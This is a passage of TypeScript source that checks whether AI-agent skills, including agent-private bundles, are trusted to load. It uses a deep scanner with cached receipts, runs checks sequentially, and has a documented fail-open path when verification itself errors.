    if (verdict.trusted) {
      loadable.push(skillId);
    } else {
      log.warn('withholding skill from agent', {
        skillId, decision: verdict.decision, staleReason: verdict.staleReason,
        reason: _withheldReasonOf(verdict),
      });
      withheld.push({ skillId, reason: _withheldReasonOf(verdict) });
    }
  }
  return { loadable, withheld };
}

/**
 * Async counterpart of `isSkillTrustedForLoad`, using the deep scanner.
 *
 * Prefer this at every call site that can await. The sync version remains for
 * contexts that genuinely cannot, and both share the receipt cache — so once a
 * deep verdict is on record, subsequent checks are the same cheap hash compare
 * either way.
 */
export async function isSkillTrustedForLoadDeep(uid: string, skillId: string): Promise<{
  trusted: boolean;
  decision: ReverifyResult['decision'];
  staleReason: StaleReason | null;
}> {
  const result = await reverifySkillDeep(uid, skillId);
  return {
    trusted: _trustedOf(result),
    decision: result.decision,
    staleReason: result.staleReason,
  };
}

/**
 * Async counterpart of `partitionSkillsByTrust`.
 *
 * Scans sequentially rather than with `Promise.all`. Each rescan spawns a Python
 * subprocess, and a library-wide ruleset upgrade invalidates every receipt at
 * once — fanning that out would launch one process per skill simultaneously.
 * Sequential keeps the worst case slow instead of making it a thundering herd,
 * and the common case does no scanning at all because receipts are still valid.
 */
export async function partitionSkillsByTrustDeep(
  uid: string,
  skillIds: readonly string[],
): Promise<{ loadable: string[]; withheld: Array<{ skillId: string; reason: WithheldReason | null }> }> {
  const loadable: string[] = [];
  const withheld: Array<{ skillId: string; reason: WithheldReason | null }> = [];
  for (const skillId of skillIds) {
    let verdict: Awaited<ReturnType<typeof isSkillTrustedForLoadDeep>>;
    try {
      verdict = await isSkillTrustedForLoadDeep(uid, skillId);
    } catch (err) {
      // Same fail-open as the sync path: a verification error is not evidence of
      // tampering, and breaking working skills on a transient IO error is worse.
      log.warn('deep trust check failed; allowing load', {
        skillId, error: (err as Error).message,
      });
      loadable.push(skillId);
      continue;
    }
    if (verdict.trusted) {
      loadable.push(skillId);
    } else {
      log.warn('withholding skill from agent', {
        skillId, decision: verdict.decision, staleReason: verdict.staleReason,
        reason: _withheldReasonOf(verdict),
      });
      withheld.push({ skillId, reason: _withheldReasonOf(verdict) });
    }
  }
  return { loadable, withheld };
}

/**
 * Resolve an agent-private skill directory. Mirrors `_resolveSkillDir` for the
 * three private roots: marketplace agent bundle skills, the legacy
 * agent-private tree, and the agent-evolved skills tree.
 */
function _resolveAgentPrivateSkillDir(uid: string, agentId: string, skillId: string): string | null {
  for (const dir of [
    path.join(userMarketplaceAgentSkillsDir(uid, agentId), skillId),
    path.join(agentPrivateSkillsDir(uid, agentId), skillId),
    path.join(agentEvolvedSkillsDir(uid, agentId), skillId),
  ]) {
    if (fs.existsSync(path.join(dir, 'SKILL.md'))) return dir;
  }
  return null;
}

/**
 * Deep re-verification for an agent-private skill, keyed by `(agentId, skillId)`
 * so it never verifies a same-named standalone install instead of its own tree.
 */
export async function reverifyAgentPrivateSkillDeep(
  uid: string,
  agentId: string,
  skillId: string,
): Promise<ReverifyResult> {
  if (!safeId(skillId) || !safeId(agentId)) {
    return {
      skillId, decision: 'unknown', rescanned: false,
      staleReason: 'payload_unreadable', receipt: null,
    };
  }
  const skillDir = _resolveAgentPrivateSkillDir(uid, agentId, skillId);
  if (!skillDir) {
    return {
      skillId, decision: 'unknown', rescanned: false,
      staleReason: 'payload_unreadable', receipt: null,
    };
  }
  return _reverifyDeep(uid, skillId, skillDir, agentId);
}

/** Trust predicate for the registry's private-skill branch. */
export async function isAgentPrivateSkillTrustedForLoadDeep(
  uid: string,
  agentId: string,
  skillId: string,
): Promise<{ trusted: boolean; decision: ReverifyResult['decision']; staleReason: StaleReason | null }> {
  const result = await reverifyAgentPrivateSkillDeep(uid, agentId, skillId);
  return {
    trusted: _trustedOf(result),
    decision: result.decision,
    staleReason: result.staleReason,
  };
}

/**
 * Partition agent-private skills by trust, sequentially (same subprocess
 * rationale as `partitionSkillsByTrustDeep`). Fail-open on verification error:
 * a transient IO problem must not strip an agent's bundled skills.
 */
export async function partitionAgentPrivateSkillsByTrustDeep(
  uid: string,
  agentId: string,
  skillIds: readonly string[],
): Promise<{ loadable: string[]; withheld: Array<{ skillId: string; reason: WithheldReason | null }> }> {
  const loadable: string[] = [];
  const withheld: Array<{ skillId: string; reason: WithheldReason | null }> = [];
  for (const skillId of skillIds) {
    try {
      const verdict = await isAgentPrivateSkillTrustedForLoadDeep(uid, agentId, skillId);
      if (verdict.trusted) loadable.push(skillId);
      else {
        log.warn('withholding agent-private skill', {
          agentId,
          skillId,
          decision: verdict.decision,
          staleReason: verdict.staleReason,
          reason: _withheldReasonOf(verdict),
        });
        withheld.push({ skillId, reason: _withheldReasonOf(verdict) });
      }
    } catch (err) {
      log.warn('agent-private deep trust check failed; allowing load', {
        agentId, skillId, error: (err as Error).message,
      });
      loadable.push(skillId);
    }
  }
  return { loadable, withheld };
}
